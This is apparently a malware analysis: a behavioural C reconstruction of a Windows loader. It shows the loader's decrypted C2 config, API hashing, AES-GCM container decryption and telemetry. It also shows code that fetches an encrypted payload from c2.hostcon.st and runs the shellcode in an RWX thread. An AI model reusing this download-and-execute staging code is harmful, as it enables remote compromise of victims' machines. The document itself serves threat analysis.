/* NOTE: the operator campaign path identifier in this recovered source was replaced with a fictional non-existent value for publication. */
// ============================================================================
//  JevilSample.exe (SHA-256 447256194f8c3c94a19a90b99c999811e6bbaf0a39297b94b
//                          4cedad3a49a3533)
//  BEHAVIORAL SOURCE RECONSTRUCTION (static analysis; original C source is
//  not embedded in the binary). Every construct below was recovered by
//  reverse-engineering the disassembly of the custom code region
//  0x140001000-0x140003500. Function names are analyst-assigned.
//
//  Toolchain facts: MSVC x64, /GS, GUI subsystem, built 2026-11-30.
//  Sections: .text .rdata .data .pdata .fptable .rsrc .reloc
// ============================================================================

#include <windows.h>

// ---------------------------------------------------------------------------
// 1. EMBEDDED CONFIG  (`.rdata` RVA 0x13688 key / 0x136A0 ciphertext)
//
//    314 ciphertext bytes XORed with a repeating 16-byte key, split on NULs
//    into exactly 5 strings (loader aborts with event "cfg" if count != 5).
// ---------------------------------------------------------------------------
static const BYTE kXorKey[16] = {           // RVA 0x13688
    0xA6,0x05,0x91,0xD6,0x56,0x8E,0xDD,0xEB,
    0x9D,0x6C,0x61,0x4F,0xAA,0xE1,0xD0,0xF2
};
static const BYTE kConfigCt[314] = { ... }; // RVA 0x136A0

// Decrypted content (see artifacts/exe_config_decrypted.txt):
//   cfg[0] "https://c2.hostcon.st/7LcIJjJpF4hpIH6kODvlHRjvbEbprp6S/conqezimmeoz"
//   cfg[1] "https://c2.hostcon.st"
//   cfg[2] "Local\\{BE4A22DA-19D8-404C-BBE0-6B3D77ABC49B}.s"
//   cfg[3] "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
//           (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.37"
//   cfg[4] "65fab0606e8cabbf1e1573a6da2f5e9ce1e0b91296436caa7dc6dcc2815c4b5f"

char* g_cfgStrings[5];      // pointers stored at g_configBuf + 0xC00 + i*8
char  g_configBuf[0xC30];   // 3120-byte global (0x14001EAD8)

// ---------------------------------------------------------------------------
// 2. API RESOLUTION (hash-based; strings below are hashed at runtime)
//
//    hash(s)  = xxhash32_finalizer( fnv1a_32(lowercase(s), seed=0x6B4EB4E2) )
//    fnv1a:   h  = 0x6B4EB4E2; for c in s: h = (h ^ c) * 0x01000193
//    finalizer: h ^= h >> 16; h *= 0x7FEB352D; h ^= h >> 15;
//               h *= 0x846CA68B; h ^= h >> 16
//
//    DLL names live in a word-stride table at RVA 0x13368 ("KERNEL32.DLL")
//    and are resolved by walking PEB->InMemoryOrderModuleList (module hash),
//    then the export table by name hash ("api-ms-win-"/"ext-ms-" forwarders
//    are skipped). winhttp.dll / ucrtbase.dll are loaded from immediates via
//    the resolved LoadLibraryA.
// ---------------------------------------------------------------------------
#define H(seed, s) api_hash(seed, s)           // algorithm above
typedef NTSTATUS (WINAPI *fn_NtCloseStub)(void);

struct Ctx {                                // 0x2E0-byte struct; offsets shown
    BYTE *stagerBuf;        // +0x000  decrypted rec1 plaintext (JVS1 payload)
    DWORD stagerLen;        // +0x008
    BYTE *rec1Ptr;          // +0x010  "pull" container record 1 (type 3)
    DWORD rec1Len;          // +0x018
    BYTE *rec2Ptr;          // +0x028  "pull" container record 2 (type 3)
    DWORD rec2Len;          // +0x030
    DWORD rec2Aux;          // +0x044  last error / result code
    char  lastStatus[0xA0]; // +0x050  log buffer (event + " err=N"), 159 max
    DWORD pad;              // +0x0F0-based fields below are qword slots
    HANDLE evDone1;         // +0x0F0  CreateEventW(FALSE,FALSE)
    HANDLE evDone2;         // +0x0F8
    HANDLE hWorker;         // +0x048  watchdog thread handle
    // resolved APIs:
    void *pfnCreateFileMappingW; // +0x110
    void *pfnExitProcess;        // +0x118
    void *pfnCreateThread;       // +0x128
    void *pfnMultiByteToWideChar;// +0x138
    void *pfnLoadLibraryA;       // +0x140
    void *pfnVirtualAlloc;       // +0x148
    void *pfnVirtualFree;        // +0x150
    void *pfnVirtualProtect;     // +0x158
    void *pfnGetExitCodeThread;  // +0x170
    void *pfnWaitForSingleObject;// +0x168
    void *pfnMapViewOfFileIAT;   // +0x100 area: section view (JVS1)
    HANDLE hSection;             // +0x100  CreateFileMappingW handle
    LPVOID  pJvsView;            // +0x108  mapped view of the named section
    void *pfnWinHttpOpen;        // +0x180
    void *pfnWinHttpCrackUrl;    // +0x188
    void *pfnWinHttpSetTimeouts; // +0x190
    void *pfnWinHttpConnect;     // +0x198
    void *pfnWinHttpOpenRequest; // +0x1A0
    void *pfnWinHttpSendRequest; // +0x1A8
    void *pfnWinHttpReceiveResp; // +0x1B0
    void *pfnWinHttpQueryHeaders;// +0x1B8
    void *pfnWinHttpQueryDataAv; // +0x1C0
    void *pfnWinHttpReadData;    // +0x1C8
    void *pfnWinHttpCloseHandle; // +0x1D0
    void *pfnVsnprintf;          // +0x1D8  ucrtbase!__stdio_common_vsnprintf_s
} g_ctx;

// ---------------------------------------------------------------------------
// 3. AES-256-GCM  (hand-rolled; primitives at 0x1400034F8/37CC/3880/...)
//    key  = hex_decode(cfg[4])              -> 32 bytes  => AES-256 (14 rounds)
//    H    = AES256_Encrypt(key, 0^16)       -> GHASH subkey (two BE64 halves)
//    per-record:
//      iv          = rec[1 .. 13)           (12 bytes)
//      J0          = iv || BE32(1)
//      keystream   = AES256_Encrypt(key, J0 + (blockIdx))  blockIdx >= 2
//      ciphertext  = rec[0x35 .. len-0x10)
//      tag         = rec[len-16 .. len)
//      GHASH input = ciphertext blocks then length block {0, len*8}
//      check       = GHASH(...) ^ E_K(J0) == tag      (encrypt-then-MAC)
//    rec[13 .. 0x35) = 40-byte auxiliary field (not used by client decryptor)
// ---------------------------------------------------------------------------
BOOL GcmDecryptType3Record(const BYTE *rec, DWORD recLen,
                           BYTE **outBuf, DWORD *outLen);   // @0x140001368

// ---------------------------------------------------------------------------
// 4. TELEMETRY  (@0x140002434)
//    POST cfg[0]  (full path /7LcIJjJpF4hpIH6kODvlHRjvbEbprp6S/conqezimmeoz)
//    Headers: Content-Type: application/json
//    WinHTTP timeouts: resolve 8000 / connect 8000 / send 12000 / recv 12000 ms
//    Body: {"stage":"exe","event":"<event>","detail":"<detail>"}
//    events seen: enter, exit, start, cfg, pull, res, exec, stager, stage,
//                 container
// ---------------------------------------------------------------------------
void TelemetryPost(const char *event, const char *detail);

// Local logger (@0x140002C48): copies event into g_ctx.lastStatus (<=159 B)
// and appends " err=<n>" when an error code is supplied.
void LogStatus(const char *event, DWORD err);

// ---------------------------------------------------------------------------
// 5. WATCHDOG THREAD  (@0x140002964, started by @0x1400028F4)
// ---------------------------------------------------------------------------
DWORD WINAPI WatchdogThread(LPVOID arg) {           // g_ctx passed via arg
    TelemetryPost("enter", "start");                // stage="exe"
    // wait for main flow (or 3-minute cap)
    WaitForSingleObject(g_ctx.evDone1, 180000);     // 0x2BF20 ms
    TelemetryPost("exit", g_ctx.lastStatus);
    SetEvent(g_ctx.evDone2);
    return 0;
}

// ---------------------------------------------------------------------------
// 6. "PULL" - fetch the encrypted container  (@0x140001AD8 -> 0x1400026A0)
// ---------------------------------------------------------------------------
static void BuildPullUrl(char *dst /*1024*/) {     // @0x140002800
    const char *base = g_cfgStrings[0];
    // truncate at the LAST '/' (keeps it), then append "pull"
    //   => https://c2.hostcon.st/7LcIJjJpF4hpIH6kODvlHRjvbEbprp6S/pull
    const char *slash = strrchr(base, '/');
    size_t n = slash - base + 1;
    memcpy(dst, base, n);
    memcpy(dst + n, "pull", 5);
}

BOOL PullContainer(struct Ctx *ctx) {
    char url[1024]; BuildPullUrl(url);
    DWORD len = 0;
    BYTE *resp = HttpGet(url, &len);                // @0x1400016F4 (WinHTTP GET)
    if (!resp)                          return 1;   // -> log "pull", err
    if (len < 8)                        { fail(4); }   // -> log "pull", err=4
    // container layout (all lengths are little-endian u32):
    //   [0..4)              len1        (>= 0x45, <= total-4-4)
    //   [4]                 rec1 type byte == 3
    //   [5 .. 4+len1)       record 1    (type-3 AES-GCM record)
    //   [4+len1 .. +4)      len2        (>= 0x45)
    //   [4+len1+4]          rec2 type byte == 3
    //   [9+len1 .. )        record 2
    DWORD len1 = *(DWORD*)(resp);
    if (len1 < 0x45 || len1 > len - 4)  { fail(5); }
    if (resp[4] != 3)                   { fail(5); }
    DWORD len2 = *(DWORD*)(resp + 4 + len1);
    if (len2 < 0x45 ||
        len2 > len - 4 - len1 - 4)      { fail(5); }
    if (resp[4 + len1 + 4] != 3)        { fail(5); }
    ctx->rec1Ptr = resp + 4;        ctx->rec1Len = len1;
    ctx->rec2Ptr = resp + 4 + len1 + 4; ctx->rec2Len = len2;
    ctx->stagerBuf = resp;          // freed later after re-fetch
    return 0;
}

// ---------------------------------------------------------------------------
// 7. STAGE ASSEMBLY  (@0x140002D5C) - named-section hand-off
//
//    Writes a "JVS1" container into the named section from cfg[2]
//    (Local\{BE4A22DA-19D8-404C-BBE0-6B3D77ABC49B}.s):
//
//      +0x00  "JVS1" | u64 version = 1 | u32 blob1Len (+0xC)
//             | u32 (4 + rec2Len) (+0x10) | u32 strlen(cfg[1]) (+0x14)
//             | u32 totalSize (+0x18)
//      +0x20  blob1  = plaintext of record 1  (parked, never executed here)
//      +0x20+blob1Len
//             "JVL2" | u8 type = 2 | rec2[1..53)  (52 B: IV + aux field)
//             | rec2[0x35 .. rec2Len)  (ciphertext + tag, verbatim)
//      +0x59+...  cfg[1] string ("https://c2.hostcon.st")
//
//    The shellcode executed from record 2 is expected to open the section by
//    name and consume this container.
// ---------------------------------------------------------------------------
BOOL BuildJvsSection(struct Ctx *ctx) {             // @0x140002D5C
    BYTE key[32];
    if (!HexDecode32(g_cfgStrings[4], key)) return 0x7B;
    DWORD total = strlen(g_cfgStrings[1]) + 0x20
                + ctx->stagerLen + ctx->rec2Len;
    if (total > 0x2000000)              return 8;   // 32 MiB sanity cap
    wchar_t wname[128];
    MultiByteToWideChar(65001, 0, g_cfgStrings[2], -1, wname, 128);
    ctx->hSection = CreateFileMappingW(
        INVALID_HANDLE_VALUE, NULL, PAGE_READWRITE, 0, total, wname);
    if (!ctx->hSection)                 return GetLastError();
    ctx->pJvsView = MapViewOfFile(ctx->hSection, FILE_MAP_WRITE, 0, 0, total);
    if (!ctx->pJvsView)                 return GetLastError();
    // ... write header + blob1 + "JVL2" record + cfg[1] as laid out above ...
    memcpy(ctx->pJvsView + 0x20, ctx->stagerBuf, ctx->stagerLen);
    // (structure written field-by-field in the original; see disassembly)
    return 0;
}

// ---------------------------------------------------------------------------
// 8. STAGE EXECUTION  (@0x1400029F0 -> @0x140002B24)
// ---------------------------------------------------------------------------
BOOL Stage(struct Ctx *ctx) {
    // 1) decrypt record 1 -> blob1 (<= 2 MiB)
    if (!GcmDecryptType3Record(ctx->rec1Ptr, ctx->rec1Len,
                               &ctx->stagerBuf, &ctx->stagerLen))
        { LogStatus("stager", 0); return FALSE; }
    if (ctx->stagerLen > 0x200000)
        { LogStatus("stager", 0); return FALSE; }

    // 2) assemble JVS1 named section (blob1 + JVL2(rec2) + cfg[1])
    DWORD rc = BuildJvsSection(ctx);
    if (rc != 0) { LogStatus("stage", rc); return FALSE; }

    // 3) decrypt record 2 -> shellcode
    if (!GcmDecryptType3Record(ctx->rec2Ptr, ctx->rec2Len,
                               &shellBuf, &shellLen))
        { LogStatus("container", 0); return FALSE; }

    // free the raw pull response and its copies
    ...

    // 4) execute: RW alloc -> copy -> RX -> thread
    LPVOID mem = VirtualAlloc(NULL, shellLen, MEM_COMMIT|MEM_RESERVE,
                              PAGE_READWRITE);
    if (!mem) return GetLastError();
    memcpy(mem, shellBuf, shellLen);
    DWORD old;
    VirtualProtect(mem, shellLen, PAGE_EXECUTE_READWRITE /*0x40*/, &old);
    HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!t) { VirtualFree(mem, 0, MEM_RELEASE); return GetLastError(); }
    return TRUE;   // thread handle kept in g_ctx for the wait loop
}

// ---------------------------------------------------------------------------
// 9. MAIN  (@0x14000103C, reached through CRT startup)
// ---------------------------------------------------------------------------
int MainFlow(void) {
    struct Ctx *ctx = &g_ctx;                       // globals 0x14001EAD0/D8
    memset(ctx, 0, 0x1E0);
    memset(g_configBuf, 0, sizeof(g_configBuf));

    if (!InitConfig(g_configBuf)) {                 // @0x140003468
        LogStatus("cfg", 0);                        // config decrypt failed
        return 1;
    }
    if (!ResolveApis(ctx))                          // @0x140001B80 (hash API)
        return 1;
    g_ctx.evDone1 = CreateEventW(NULL, FALSE, FALSE, NULL);   // @0x1400028F4
    g_ctx.evDone2 = CreateEventW(NULL, FALSE, FALSE, NULL);
    g_ctx.hWorker = CreateThread(NULL, 0, WatchdogThread, ctx, 0, NULL);

    LogStatus("enter", 0);
    if (PullContainer(ctx) != 0)                    goto shutdown; // "pull"/"res"
    if (!Stage(ctx))                                goto shutdown; // "stager"/"stage"/"container"

    // wait loop on the shellcode thread
    HANDLE t = OpenThreadItself(...);
    for (;;) {
        DWORD w = WaitForSingleObject(t, 4000);     // 0xFA0 ms
        DWORD code = 0; GetExitCodeThread(t, &code);
        char buf[0x80];
        if (w == WAIT_TIMEOUT)
            snprintf(buf, sizeof buf, "ok alive f=%lx", code);   // @0x1400011B3
        else {
            GetExitCodeThread(t, &code2);
            snprintf(buf, sizeof buf, "ok exit:%lx f=%lx", code, code2);
        }
        ConsoleWrite(buf);                          // @0x1400028B4 (GetStdHandle)
        if (w != WAIT_TIMEOUT) break;
    }
    WaitForSingleObject(t, INFINITE);               // keep hosting if alive

shutdown:
    LogStatus("exit", 0);
    ConsoleWrite(g_ctx.lastStatus);
    Cleanup(ctx);                                   // VirtualFree(MEM_RELEASE)
    ((void (WINAPI*)(UINT))pfnExitProcess)(0);      // jmp [ctx+0x118]
    return 0;
}

// ---------------------------------------------------------------------------
// 10. HTTP GET core (@0x1400016F4) - used for the "pull" request
//     WinHttpOpen(UA=cfg[3]) -> WinHttpSetTimeouts(8000,8000,15000,25000)
//     -> CrackUrl -> Connect -> OpenRequest("GET", path,
//        WINHTTP_FLAG_SECURE if https) -> Send -> Receive
//     -> require HTTP 200 -> QueryDataAvailable/ReadData loop
//     (heap buffer doubling from 64 KiB, hard cap 8 MiB) -> return bytes
// ---------------------------------------------------------------------------
